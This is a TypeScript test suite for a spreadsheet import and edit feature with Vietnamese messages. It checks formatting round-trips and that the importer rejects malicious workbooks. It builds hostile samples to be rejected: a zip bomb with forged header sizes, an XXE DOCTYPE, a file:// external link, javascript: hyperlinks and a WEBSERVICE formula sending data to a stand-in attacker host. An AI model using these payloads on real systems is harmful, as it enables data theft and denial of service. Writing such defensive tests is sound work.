import assert from "node:assert/strict";
import { test } from "node:test";
import ExcelJS from "exceljs";
import JSZip from "jszip";
import { openExcelTable } from "../../src/frontend/infrastructure/documents/excel-table";
import {
  checkXlsxArchive,
  verifyXlsxArchive,
} from "../../src/frontend/infrastructure/documents/xlsx-limits";

async function fixture() {
  const workbook = new ExcelJS.Workbook();
  const sheet = workbook.addWorksheet("Bảng khách");
  sheet.mergeCells("A1:D2");
  sheet.getCell("A1").value = "BÁO GIÁ CỦA KHÁCH";
  sheet.getCell("A1").font = { bold: true, size: 16 };
  sheet.getCell("A1").fill = {
    type: "pattern",
    pattern: "solid",
    fgColor: { argb: "FF123456" },
  };
  sheet.getColumn("A").width = 34;
  sheet.getRow(3).height = 42;
  sheet.getCell("A3").value = "Cửa nhôm";
  sheet.getCell("B3").value = 2.34;
  sheet.getCell("B3").numFmt = "0.000";
  sheet.getCell("B3").border = {
    bottom: { style: "double", color: { argb: "FF123456" } },
  };
  sheet.getCell("C3").value = 1000000;
  sheet.getCell("D3").value = { formula: "B3*C3", result: 2340000 };
  workbook.addWorksheet("Khác").getCell("A1").value = "Giữ nguyên";
  return new Uint8Array(await workbook.xlsx.writeBuffer()).buffer;
}
test("customer table edits retain merged layout, formats, formulas and other sheets on round trip", async () => {
  const session = await openExcelTable(await fixture());
  const id = session.sheets[0].id;
  const view = session.view(id, "B2:D3");
  assert.equal(view.range, "A1:D3");
  assert.equal(view.rows[0].cells[0].rowSpan, 2);
  assert.equal(view.rows[0].cells[0].colSpan, 4);
  assert.equal(view.rows[0].cells[0].style.backgroundColor, "#123456");
  session.edit(id, "A3", "Cửa sửa lại");
  session.edit(id, "B3", "0,456");
  assert.throws(() => session.edit(id, "D3", "1"), /giữ nguyên/);
  assert.throws(() => session.edit(id, "B3", "1.000.000"), /phân cách/);
  session.edit(id, "B3", "");
  assert.throws(() => session.edit(id, "B3", "abc"), /nhập số/);
  session.edit(id, "B3", "2.34");
  // User input beginning with '=' must stay literal text, never become a formula.
  session.edit(id, "A3", '=HYPERLINK("https://example.test")');
  const result = new ExcelJS.Workbook();
  const exported = new Uint8Array(await session.export()).buffer;
  await result.xlsx.load(exported);
  const sheet = result.getWorksheet("Bảng khách")!;
  assert.deepEqual(sheet.model.merges, ["A1:D2"]);
  assert.equal(sheet.getColumn("A").width, 34);
  assert.equal(sheet.getRow(3).height, 42);
  assert.equal(sheet.getCell("B3").numFmt, "0.000");
  assert.equal(sheet.getCell("B3").border.bottom?.style, "double");
  assert.equal(sheet.getCell("B3").value, 2.34);
  assert.equal(sheet.getCell("A3").type, ExcelJS.ValueType.String);
  assert.equal(
    sheet.getCell("A3").value,
    '\'=HYPERLINK("https://example.test")',
  );
  assert.equal(sheet.getCell("D3").formula, "B3*C3");
  assert.equal(sheet.getCell("D3").result, undefined);
  assert.equal(result.getWorksheet("Khác")!.getCell("A1").value, "Giữ nguyên");
  const zip = await JSZip.loadAsync(exported);
  assert.match(
    await zip.file("xl/workbook.xml")!.async("string"),
    /fullCalcOnLoad="1"/,
  );
  assert.doesNotMatch(
    await zip.file("xl/worksheets/sheet1.xml")!.async("string"),
    /<c r="D3"[^>]*>.*?<v>2340000<\/v>/,
  );
  assert.throws(() => session.view(id, "A1:XFD1048576"), /120 dòng/);
  assert.throws(() => session.view(id, "D4:A1"), /Ô cuối/);
});

test("empty cells edited with numbers save as real numbers while preserving phone numbers and text-formatted cells", async () => {
  const wb = new ExcelJS.Workbook();
  const ws = wb.addWorksheet("Báo giá");
  ws.getCell("A1").value = "Hạng mục";
  ws.getCell("B1").value = "Đơn giá";
  ws.getCell("C1").value = "SĐT";
  ws.getCell("D1").value = "Mã text";
  ws.getCell("D2").numFmt = "@";
  ws.getCell("E2").value = { formula: "B2*2", result: 0 };
  ws.getCell("E3").value = { sharedFormula: "E2", result: 999999 };
  const bytes = new Uint8Array(await wb.xlsx.writeBuffer()).buffer;

  const session = await openExcelTable(bytes);
  const id = session.sheets[0].id;
  session.edit(id, "B2", "2000000");
  session.edit(id, "B3", "0,456");
  session.edit(id, "C2", "0903805360");
  session.edit(id, "D2", "12345");

  const exported = new Uint8Array(await session.export()).buffer;
  const loaded = new ExcelJS.Workbook();
  await loaded.xlsx.load(exported);
  const sheet = loaded.getWorksheet("Báo giá")!;
  assert.equal(sheet.getCell("B2").type, ExcelJS.ValueType.Number);
  assert.equal(sheet.getCell("B2").value, 2000000);
  assert.equal(sheet.getCell("B3").type, ExcelJS.ValueType.Number);
  assert.equal(sheet.getCell("B3").value, 0.456);
  assert.equal(sheet.getCell("C2").type, ExcelJS.ValueType.String);
  assert.equal(sheet.getCell("C2").value, "0903805360");
  assert.equal(sheet.getCell("D2").type, ExcelJS.ValueType.String);
  assert.equal(sheet.getCell("D2").value, "12345");
  assert.equal(sheet.getCell("E2").formula, "B2*2");
  assert.equal(sheet.getCell("E2").result, undefined);
  assert.equal(sheet.getCell("E3").result, undefined);
});

test("import rejects non-xlsx, huge expanded archives, spoofed zip bombs, XXE, external links and dangerous formulas", async () => {
  assert.throws(() => checkXlsxArchive(new ArrayBuffer(10)), /không hợp lệ/);
  const archive = await JSZip.loadAsync(await fixture());
  archive.file("xl/externalLinks/externalLink1.xml", "external");
  const external = await archive.generateAsync({ type: "arraybuffer" });
  assert.throws(() => checkXlsxArchive(external), /không hợp lệ/);
  archive.remove("xl/externalLinks");

  // Dangerous OOXML parts (OLE embeddings, ActiveX, XLM macrosheets)
  for (const dangerous of [
    "xl/embeddings/oleObject1.bin",
    "xl/activeX/activeX1.xml",
    "xl/macrosheets/sheet1.xml",
    "xl/queryTables/queryTable1.xml",
  ]) {
    const copy = await JSZip.loadAsync(await fixture());
    copy.file(dangerous, "payload");
    const buf = await copy.generateAsync({ type: "arraybuffer" });
    assert.throws(() => checkXlsxArchive(buf), /không hợp lệ/, dangerous);
  }

  // Standard expanded-size zip bomb
  archive.file("large.xml", "a".repeat(25 * 1024 * 1024));
  const bomb = await archive.generateAsync({
    type: "arraybuffer",
    compression: "DEFLATE",
  });
  assert.throws(() => checkXlsxArchive(bomb), /giải nén quá lớn/);

  // Spoofed ZIP header bomb: forge uncompressedSize in both local & central headers to 100 bytes
  const spoofed = bomb.slice(0);
  const view = new DataView(spoofed);
  const largeNameBytes = new TextEncoder().encode("large.xml");
  for (let i = 0; i < spoofed.byteLength - 46; i++) {
    const sig = view.getUint32(i, true);
    if (sig === 0x04034b50) {
      const nLen = view.getUint16(i + 26, true);
      if (
        nLen === largeNameBytes.length &&
        new TextDecoder().decode(new Uint8Array(spoofed, i + 30, nLen)) ===
          "large.xml"
      ) {
        view.setUint32(i + 22, 100, true);
      }
    } else if (sig === 0x02014b50) {
      const nLen = view.getUint16(i + 28, true);
      if (
        nLen === largeNameBytes.length &&
        new TextDecoder().decode(new Uint8Array(spoofed, i + 46, nLen)) ===
          "large.xml"
      ) {
        view.setUint32(i + 24, 100, true);
      }
    }
  }
  await assert.rejects(() => verifyXlsxArchive(spoofed), /giải nén quá lớn/);

  // XML DOCTYPE / ENTITY rejection
  const xxe = await JSZip.loadAsync(await fixture());
  xxe.file(
    "xl/workbook.xml",
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe "boom">]><workbook/>',
  );
  const xxeBuf = await xxe.generateAsync({ type: "arraybuffer" });
  await assert.rejects(() => verifyXlsxArchive(xxeBuf), /không hợp lệ/);

  // Malicious external relationship (file:// or SMB NTLM leak)
  const badRel = await JSZip.loadAsync(await fixture());
  badRel.file(
    "xl/worksheets/_rels/sheet1.xml.rels",
    '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="file:///C:/Windows/win.ini" TargetMode="External"/></Relationships>',
  );
  const badRelBuf = await badRel.generateAsync({ type: "arraybuffer" });
  await assert.rejects(() => verifyXlsxArchive(badRelBuf), /không hợp lệ/);

  // Dangerous formula in untrusted customer workbook (WEBSERVICE / DDE)
  const evilFormulaWb = new ExcelJS.Workbook();
  evilFormulaWb.addWorksheet("Sheet1").getCell("A1").value = {
    formula: 'WEBSERVICE("https://attacker.test/steal")',
    result: "",
  };
  const evilFormulaBuf = new Uint8Array(await evilFormulaWb.xlsx.writeBuffer())
    .buffer;
  await assert.rejects(
    () => openExcelTable(evilFormulaBuf),
    /công thức.*không an toàn/i,
  );

  // Unsafe hyperlink scheme (javascript:)
  const evilLinkWb = new ExcelJS.Workbook();
  evilLinkWb.addWorksheet("Sheet1").getCell("A1").value = {
    text: "Click",
    hyperlink: "javascript:alert(1)",
  };
  const evilLinkBuf = new Uint8Array(await evilLinkWb.xlsx.writeBuffer())
    .buffer;
  await assert.rejects(
    () => openExcelTable(evilLinkBuf),
    /liên kết không an toàn|không hợp lệ/i,
  );
});
